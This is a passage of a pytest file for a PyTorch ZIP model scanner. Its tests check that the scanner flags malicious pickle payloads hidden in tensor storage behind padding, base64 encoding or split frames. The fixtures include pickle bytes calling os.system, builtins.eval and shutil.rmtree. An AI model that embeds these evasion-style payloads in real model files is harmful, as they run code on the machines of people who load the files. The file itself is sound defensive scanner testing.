        work_budget_remaining: list[int] | None = None,
    ) -> bool:
        assert fail_closed_on_unknown_after_extension is True
        assert nested_literal_depth == 0
        assert search_end is None
        remaining_budget_seen.append(parse_budget_remaining[0])
        PyTorchZipScanner._consume_raw_nested_structural_parse_budget(parse_budget_remaining)
        return False

    monkeypatch.setattr(
        PyTorchZipScanner,
        "_raw_nested_extension_opcode_candidate_has_structural_signal",
        staticmethod(no_signal),
    )

    assert not PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(b"\x82\x010" * 4)
    assert remaining_budget_seen == [
        pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES,
        pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES - 1,
        pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES - 2,
        pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES - 3,
    ]


def test_pytorch_zip_discovery_charges_detected_expanded_probe_once(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_detected_expanded_probe_budget_once.pt"
    malicious_suffix = _malicious_proto0_system_payload()
    storage_blob = b"N." + (b" " * 5000) + malicious_suffix
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    budget = [len(storage_blob)]
    result = ScanResult(scanner_name="pytorch_zip")
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            zip_file,
            entry,
            result,
            max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
            padding_probe_bytes_remaining=budget,
        )

    assert looks_like_pickle is True
    assert budget == [0]


def test_pytorch_zip_discovery_keeps_detected_probe_after_budget_exhaustion(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_detected_expanded_probe_after_budget.pt"
    malicious_suffix = _malicious_proto0_system_payload()
    storage_blob = b"N." + (b" " * 5000) + malicious_suffix
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    budget = [0]
    result = ScanResult(scanner_name="pytorch_zip")
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            zip_file,
            entry,
            result,
            max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
            padding_probe_bytes_remaining=budget,
        )

    assert looks_like_pickle is True
    assert budget == [0]


def test_pytorch_zip_discovery_rejects_undetected_probe_after_budget_exhaustion(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_undetected_expanded_probe_after_budget.pt"
    storage_blob = b"S" + (b"x" * 5000)
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    budget = [0]
    result = ScanResult(scanner_name="pytorch_zip")
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        with pytest.raises(ValueError, match="trusted PyTorch storage padding probe budget exceeded"):
            scanner._trusted_storage_entry_looks_like_pickle(
                zip_file,
                entry,
                result,
                max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
                padding_probe_bytes_remaining=budget,
            )

    assert budget == [0]


def test_pytorch_zip_discovery_charges_expanded_probe_budget_for_actual_small_member(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_small_member_expanded_probe_budget.pt"
    storage_blob = b"N." + (b" " * 18)
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    budget = [64]
    result = ScanResult(scanner_name="pytorch_zip")
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            zip_file,
            entry,
            result,
            max_probe_bytes=pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES,
            padding_probe_bytes_remaining=budget,
        )

    assert looks_like_pickle is False
    assert budget == [64 - len(storage_blob)]


def test_pytorch_zip_discovery_charges_deferred_expanded_probe_budget(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_deferred_expanded_probe_budget.pt"
    storage_blob = b"N." + (b"N" * 4094) + b"X"
    storage_blob += b" " * (-len(storage_blob) % 4)
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/data/0", storage_blob)

    scanner = PyTorchZipScanner()
    budget = [64]
    result = ScanResult(scanner_name="pytorch_zip")
    with zipfile.ZipFile(model_path) as zip_file:
        entry = zip_file.getinfo("archive/data/0")
        looks_like_pickle = scanner._trusted_storage_entry_looks_like_pickle(
            zip_file,
            entry,
            result,
            padding_probe_bytes_remaining=budget,
        )

    assert looks_like_pickle is False
    assert budget == [60]


def test_pytorch_zip_discovery_skips_many_padding_only_expanded_probe_storages(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_many_padding_only_expanded.pt"
    storage_blob = b"N." + (b"\x00" * 240_006)
    element_count = _float_storage_element_count_for_bytes(storage_blob)
    data_pkl_payload = (
        b"\x80\x04]("
        + b"".join(
            _pytorch_storage_binpersid_expr(str(index), storage_name="FloatStorage", element_count=element_count)
            for index in range(16)
        )
        + b"e."
    )
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", data_pkl_payload)
        for index in range(16):
            zip_file.writestr(f"archive/data/{index}", storage_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    _assert_clean_metadata_pickle_only(result)
    assert not any(
        str(item.location).endswith(tuple(f"archive/data/{index}" for index in range(16))) for item in result.issues
    )


def test_pytorch_zip_discovery_skips_many_padding_only_storages_over_budget(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_many_padding_only_over_budget.pt"
    storage_blob = b"N." + (b"\x00" * 240_006)
    element_count = _float_storage_element_count_for_bytes(storage_blob)
    data_pkl_payload = (
        b"\x80\x04]("
        + b"".join(
            _pytorch_storage_binpersid_expr(str(index), storage_name="FloatStorage", element_count=element_count)
            for index in range(18)
        )
        + b"e."
    )
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", data_pkl_payload)
        for index in range(18):
            zip_file.writestr(f"archive/data/{index}", storage_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    discovery_check = next(check for check in result.checks if check.name == "Pickle Discovery")
    assert discovery_check.status == CheckStatus.FAILED
    assert discovery_check.details["entries"][0]["exception_type"] == "ValueError"
    assert "padding probe budget exceeded" in discovery_check.details["entries"][0]["exception"]
    assert not any(
        str(item.location).endswith(tuple(f"archive/data/{index}" for index in range(18))) for item in result.issues
    )


def test_pytorch_zip_discovery_scans_late_malicious_storage_probe_before_deferred_padding_probes(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_storage_probe_late_malicious_before_padding.pt"
    padding_blob = b"N." + (b"\x00" * pytorch_zip_scanner_module._PICKLE_DISCOVERY_PADDING_PROBE_BYTES)
    padding_blob += b"\x00" * (-len(padding_blob) % 4)
    malicious_blob = b"N." + (b" " * 4093) + _malicious_proto0_system_payload()
    malicious_blob += b" " * (-len(malicious_blob) % 4)
    data_pkl_payload = (
        b"\x80\x04]("
        + b"".join(_pytorch_storage_binpersid_expr(str(index), storage_name="FloatStorage") for index in range(17))
        + b"e."
    )
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", data_pkl_payload)
        for index in range(16):
            zip_file.writestr(f"archive/data/{index}", padding_blob)
        zip_file.writestr("archive/data/16", malicious_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    assert "archive/data/16" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/16"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_continues_deferred_padding_after_nul_verification_budget_gap(
    monkeypatch: pytest.MonkeyPatch,
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_deferred_nul_budget_gap.pt"
    padding_blob = b"N." + (b"\x00" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_PADDING_PROBE_BYTES + 128))
    padding_blob += b"\x00" * (-len(padding_blob) % 4)
    malicious_blob = b"N." + (b"\x00" * 4094) + _malicious_proto0_system_payload()
    malicious_blob += b"\x00" * (-len(malicious_blob) % 4)
    data_pkl_payload = (
        b"\x80\x04]("
        + _pytorch_storage_binpersid_expr(
            "0",
            storage_name="FloatStorage",
            element_count=_float_storage_element_count_for_bytes(padding_blob),
        )
        + _pytorch_storage_binpersid_expr(
            "1",
            storage_name="FloatStorage",
            element_count=_float_storage_element_count_for_bytes(malicious_blob),
        )
        + b"e."
    )
    monkeypatch.setattr(pytorch_zip_scanner_module, "_PICKLE_DISCOVERY_NUL_PADDING_VERIFY_BUDGET_BYTES", 64)
    with zipfile.ZipFile(model_path, "w") as zip_file:
        zip_file.writestr("archive/version", "3\n")
        zip_file.writestr("archive/byteorder", "little")
        zip_file.writestr("archive/data.pkl", data_pkl_payload)
        zip_file.writestr("archive/data/0", padding_blob)
        zip_file.writestr("archive/data/1", malicious_blob)

    result = PyTorchZipScanner().scan(str(model_path))

    assert result.success is False
    assert result.metadata["pickle_verdict"] == "malicious"
    assert "archive/data/1" in result.metadata["pickle_files"]
    discovery_check = next(check for check in result.checks if check.name == "Pickle Discovery")
    assert discovery_check.status == CheckStatus.FAILED
    assert any(entry["zip_entry"] == "archive/data/0" for entry in discovery_check.details["entries"])
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/1"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_skips_padding_only_at_padding_probe_limit(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_padding_only_at_probe_limit.pt"
    storage_blob = b"N." + (b"\x00" * (pytorch_zip_scanner_module._PICKLE_DISCOVERY_PADDING_PROBE_BYTES - len(b"N.")))
    result = _scan_referenced_float_storage(model_path, storage_blob)

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_scans_raw_nested_binary_prefix_at_padding_probe_boundary(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_raw_nested_at_probe_boundary.pt"
    boundary_prefix = b"!\x80\x04N"
    padding_len = pytorch_zip_scanner_module._PICKLE_DISCOVERY_PADDING_PROBE_BYTES - len(b"N.") - len(boundary_prefix)
    storage_blob = b"N." + (b"\x00" * padding_len) + boundary_prefix + _malicious_proto0_system_payload()
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"\x00")

    assert result.success is False
    assert result.metadata.get("pickle_verdict") == "malicious"
    assert result.metadata["pickle_files"] == ["archive/data.pkl", "archive/data/0"]
    assert any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_marks_oversized_length_operand_incomplete(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_oversized_length_operand.pt"
    storage_blob = b"N." + b"X" + (70_000).to_bytes(4, "little") + (b"A" * 70_000)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]
    discovery_check = next(check for check in result.checks if check.name == "Pickle Discovery")
    assert discovery_check.status == CheckStatus.FAILED
    assert discovery_check.details["zip_entries"] == ["archive/data/0"]


@pytest.mark.parametrize(
    ("previous_frame", "header_bytes_in_probe"),
    [
        pytest.param(b"", 8, id="split-header"),
        pytest.param(b"", 9, id="payload-outside-probe"),
        pytest.param(_pickle_frame(b"]"), 1, id="split-second-header"),
    ],
)
def test_pytorch_zip_discovery_scans_frame_crossing_trusted_probe_boundary(
    tmp_path: Path, previous_frame: bytes, header_bytes_in_probe: int
) -> None:
    frames = previous_frame + _pickle_frame(_malicious_proto0_system_payload())
    storage = _storage_at_trusted_probe(frames, len(previous_frame) + header_bytes_in_probe)
    _assert_referenced_storage_critical(tmp_path / "storage.pt", storage)


def test_pytorch_zip_discovery_scans_frame_first_trivial_pickle_before_large_padding(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_frame_first_trivial_before_large_padding.pt"
    storage_blob = _pickle_frame(b"N.") + b" " * 5000 + _malicious_proto0_system_payload()
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_marks_oversized_frame_payload_incomplete(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_oversized_frame_payload.pt"
    frame_body = b"J\x01\x00\x00\x00" + b"X" + (70_000).to_bytes(4, "little") + (b"A" * 70_000)
    frame_body += _malicious_proto0_system_payload()
    frame = b"\x95" + len(frame_body).to_bytes(8, "little") + frame_body
    storage_blob = b"N." + frame
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert result.metadata["pickle_files"] == ["archive/data.pkl"]


def test_pytorch_zip_discovery_scans_security_opcode_ending_at_trusted_probe_boundary(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_global_opcode_boundary.pt"
    global_opcode = b"cbuiltins\neval\n"
    storage_blob = _storage_at_trusted_probe(global_opcode, len(global_opcode)) + b"(S'echo hidden'\ntR."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_long_string_trailing_pickle_after_trivial_scalar_prefix(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_long_string_trailing_pickle.pt"
    storage_blob = b"N.S'" + (b"A" * 4200) + b"'\n" + _malicious_proto0_system_payload()
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_long_global_operand_crossing_trusted_probe_boundary(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_long_global_operand_pickle.pt"
    storage_blob = b"N." + (b"c" * 4094) + b"\nignored\n." + _malicious_proto0_system_payload()
    _assert_referenced_storage_critical(model_path, storage_blob)


@pytest.mark.parametrize(
    ("padding", "count"),
    [
        pytest.param(b" ", 4094, id="text-at-trusted-boundary"),
        pytest.param(b" ", 50_000, id="text-past-trusted-boundary"),
        pytest.param(b" ", 65_536, id="expanded-text"),
        pytest.param(b"\0", 65_536, id="expanded-nul"),
        pytest.param(b"\xff", 4094, id="malformed-separator-at-trusted-boundary"),
        pytest.param(b"\xff", 65_536, id="expanded-malformed-separator"),
        pytest.param(b"N", 4094, id="unfinished-trivial-opcodes"),
    ],
)
def test_pytorch_zip_discovery_scans_pickle_after_padding(tmp_path: Path, padding: bytes, count: int) -> None:
    storage = b"N." + padding * count + _malicious_proto0_system_payload()
    _assert_referenced_storage_critical(tmp_path / "storage.pt", storage)


def test_pytorch_zip_discovery_scans_pickle_after_nul_padding_with_bad_storage_crc(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_nul_padding_bad_crc_pickle.pt"
    storage_blob = b"N." + (b"\x00" * 65536) + _malicious_proto0_system_payload()
    storage_blob += b" " * (-len(storage_blob) % 4)
    _write_referenced_float_storage(model_path, storage_blob)
    _corrupt_zip_member_crc(model_path, "archive/data/0")

    result = PyTorchZipScanner().scan(str(model_path))

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )
    assert any(
        check.name == "PyTorch ZIP CRC Handling"
        and check.details.get("zip_entry") == "archive/data/0"
        and check.details.get("relaxed_crc") is True
        for check in result.checks
    )


def test_pytorch_zip_discovery_skips_complete_text_padding_prefix(tmp_path: Path) -> None:
    _assert_storage_padding_clean(tmp_path, ("referenced_scalar_prefix_complete_text_padding.pt"), (b" "), (5002))


@pytest.mark.parametrize(
    "make_prefix",
    [
        pytest.param(lambda: b"N." * 600, id="many-none"),
        pytest.param(lambda: b"N." * 2048, id="none-filling-trusted-probe"),
        pytest.param(lambda: b"N." + b"I1\n." * 1200, id="many-int"),
        pytest.param(lambda: b"N.#", id="comment-after-none"),
        pytest.param(lambda: b"N.#" + b"N." * 1200, id="comment-before-many-none"),
        pytest.param(lambda: b"N." + b"I1\n." * 1200 + b"#", id="comment-after-many-int"),
    ],
)
def test_pytorch_zip_discovery_scans_pickle_after_trivial_streams(
    tmp_path: Path, make_prefix: Callable[[], bytes]
) -> None:
    _assert_referenced_storage_critical(tmp_path / "storage.pt", make_prefix() + _malicious_proto0_system_payload())


@pytest.mark.parametrize(
    ("opcode", "bytes_in_probe", "benign_tail"),
    [
        pytest.param(b"S'tensor-name'\n.", 1, b"", id="proto0-string"),
        pytest.param(b"Nq\x00", 2, b".", id="memo-binput"),
        pytest.param(b"Nr\x00\x00\x00\x00", 2, b".", id="memo-long-binput"),
    ],
)
@pytest.mark.parametrize("hidden_pickle", [True, False], ids=["hidden-pickle", "benign"])
def test_pytorch_zip_discovery_operand_split_at_trusted_probe_boundary(
    tmp_path: Path, opcode: bytes, bytes_in_probe: int, benign_tail: bytes, hidden_pickle: bool
) -> None:
    path = tmp_path / "storage.pt"
    storage = _storage_at_trusted_probe(opcode, bytes_in_probe)
    if hidden_pickle:
        _assert_referenced_storage_critical(path, storage + _malicious_proto0_system_payload())
        return

    result = _scan_referenced_float_storage(path, storage + benign_tail, pad_with=b" ")
    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def test_pytorch_zip_discovery_scans_truncated_inst_operand_after_trivial_stream_at_trusted_probe_boundary(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_split_inst_operand_pickle.pt"
    storage_blob = _storage_at_trusted_probe(b"iposix\nsystem\n(S'echo hidden'\ntR.", 1)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.rule_code in {"S901", "S902"}
        and issue.details.get("pickle_filename") == "archive/data/0"
        and issue.details.get("analysis_incomplete") is True
        for issue in result.issues
    )


def test_pytorch_zip_discovery_routes_nested_extension_reference_literal_storage(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_extension_literal_pickle.pt"
    storage_blob = b"U\x03\x82\x01.."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.details.get("pickle_rule_code") == "EXTENSION_REF"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_routes_base64_extension_reduce_literal_storage(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_base64_extension_reduce_literal_pickle.pt"
    storage_blob = b"S'ggFOMClSLg=='\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.rule_code == "S601" and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )
    assert any(
        issue.details.get("pickle_rule_code") == "DANGEROUS_CALL"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_scans_malformed_separator_at_trusted_probe_boundary(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_prefix_split_malformed_separator_pickle.pt"
    storage_blob = _storage_at_trusted_probe(b"!S'AAAAAAcos\\x0asystem\\x0a)R.BBBB'\n.", 1)
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_does_not_route_benign_getattr_literal_storage(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_benign_getattr.pt"
    storage_blob = _proto0_string_literal(b"getattr(obj, 'bar')")
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)
    assert not any(check.details.get("pickle_filename") == "archive/data/0" for check in result.checks)


def test_pytorch_zip_discovery_scans_scalar_literal_with_raw_nested_pickle(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_raw_nested_pickle.pt"
    storage_blob = b"S'AAAAAAcos\\x0asystem\\x0a)R.BBBB'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_scalar_literal_with_encoded_nested_pickle(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_encoded_nested_pickle.pt"
    storage_blob = b"S'" + base64.b64encode(_malicious_proto0_system_payload()) + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_routes_binunicode8_literal_after_trivial_prefix(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_binunicode8_literal_after_trivial_prefix.pt"
    encoded_payload = base64.b64encode(_malicious_proto0_system_payload())
    storage_blob = b"N." + _pickle_binunicode8(encoded_payload) + b"."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert result.metadata.get("pickle_verdict") == "malicious"
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


@pytest.mark.parametrize(
    "encoded_literal",
    [
        pytest.param("Y29zCnBvcGVuCi4=", id="short-base64"),
        pytest.param("a636f730a73797374656d0a2e", id="odd-offset-hex"),
    ],
)
def test_pytorch_zip_discovery_scans_short_encoded_nested_pickle_storage_literal(
    tmp_path: Path,
    encoded_literal: str,
) -> None:
    model_path = tmp_path / "referenced_scalar_literal_short_encoded_nested_pickle.pt"
    storage_blob = pickle.dumps(encoded_literal, protocol=0)
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b"\x00")

    assert result.success is False
    assert result.metadata.get("pickle_verdict") == "malicious"
    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_fails_closed_for_encoded_nested_pickle_after_candidate_budget(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_scalar_literal_encoded_budget_gap.pt"
    nested_payload = b"cshutil\nrmtree\n(S'/tmp/modelaudit'\ntR."
    encoded_payload = base64.b64encode(
        (b"c" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)) + (b"Z" * 9000) + nested_payload
    )
    storage_blob = b"S'" + encoded_payload + b"'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert result.success is False
    assert "archive/data/0" in result.metadata["pickle_files"]


def test_pytorch_zip_discovery_scans_shifted_base64_scalar_literal_nested_pickle(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_shifted_encoded_nested_pickle.pt"
    nested_payload = _malicious_proto0_system_payload()
    storage_blob = b"S'" + (b"A" * 65) + base64.b64encode(nested_payload) + (b"A" * 64) + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_padded_base64_scalar_before_following_token(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_padded_base64_before_token.pt"
    malicious = base64.b64encode(b"cposix\nsystem\n)R.")
    assert malicious.endswith(b"=")
    storage_blob = b"S'" + malicious + base64.b64encode(b"benign") + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_padded_base64_scalar_before_short_suffix(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_padded_base64_before_short_suffix.pt"
    malicious = base64.b64encode(b"cposix\nsystem\n)R.")
    assert malicious.endswith(b"=")
    storage_blob = b"S'" + malicious + b"AAAA" + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_padded_base64_scalar_between_following_tokens(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_padded_base64_between_tokens.pt"
    safe_prefix = base64.b64encode(b"safe")
    malicious = base64.b64encode(b"cposix\nsystem\n)R.")
    assert safe_prefix.endswith(b"=")
    assert malicious.endswith(b"=")
    storage_blob = b"S'" + safe_prefix + malicious + base64.b64encode(b"benign") + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_skips_padded_base64_scalar_near_match(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_padded_base64_near_match.pt"
    storage_blob = b"S'" + base64.b64encode(b"safe") + base64.b64encode(b"benign") + b"'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_skips_padded_base64_scalar_short_suffix_near_match(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_padded_base64_short_suffix_near_match.pt"
    storage_blob = b"S'" + base64.b64encode(b"safe") + b"AAAA" + b"'\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_skips_multiple_padded_base64_scalar_near_match(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_padded_base64_multi_near_match.pt"
    storage_blob = (
        b"S'" + base64.b64encode(b"safe") + base64.b64encode(b"public") + base64.b64encode(b"benign") + b"'\n."
    )
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    _assert_clean_metadata_pickle_only(result)
    assert not any(issue.details.get("pickle_filename") == "archive/data/0" for issue in result.issues)


def test_pytorch_zip_discovery_scans_scalar_literal_before_trailing_trivial_stream(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_before_trailing_trivial_stream.pt"
    nested_payload = _malicious_proto0_system_payload()
    storage_blob = b"S'" + base64.b64encode(nested_payload) + b"'\n.N."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_scalar_literal_after_trivial_stream(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_after_trivial_stream.pt"
    nested_payload = _malicious_proto0_system_payload()
    storage_blob = b"N.S'" + base64.b64encode(nested_payload) + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_scalar_literal_after_clean_nontrivial_stream(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_after_clean_nontrivial_stream.pt"
    nested_payload = _malicious_proto0_system_payload()
    storage_blob = b"N.]\x85.S'" + base64.b64encode(nested_payload) + b"'\n."
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_preserves_suspicious_literal_after_trivial_stream(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_suspicious_literal_after_trivial_stream.pt"
    storage_blob = b"N.]S'__reduce__'\na."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.details.get("pickle_filename") == "archive/data/0"
        and issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_scans_scalar_literal_after_benign_binary_prefix(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_after_benign_binary_prefix.pt"
    storage_blob = _proto0_string_literal(b"\x80\x04N.\xff" + _malicious_proto0_system_payload())
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_scalar_literal_with_escaped_binary_nested_pickle(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_escaped_binary_nested_pickle.pt"
    storage_blob = _proto0_string_literal(_malicious_eval_pickle_payload())
    _assert_referenced_storage_critical(model_path, storage_blob)


def test_pytorch_zip_discovery_scans_scalar_literal_with_suspicious_string(tmp_path: Path) -> None:
    model_path = tmp_path / "referenced_scalar_literal_suspicious_string.pt"
    storage_blob = b"S'eval('\n."
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert result.metadata["pickle_verdict"] == "suspicious"
    assert any(
        issue.severity == IssueSeverity.WARNING
        and issue.details.get("pickle_rule_code") == "SUSPICIOUS_STRING"
        and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def test_pytorch_zip_discovery_preserves_spooled_line_continuation_suspicious_string(
    tmp_path: Path,
) -> None:
    model_path = tmp_path / "referenced_spooled_line_continuation_suspicious_string.pt"
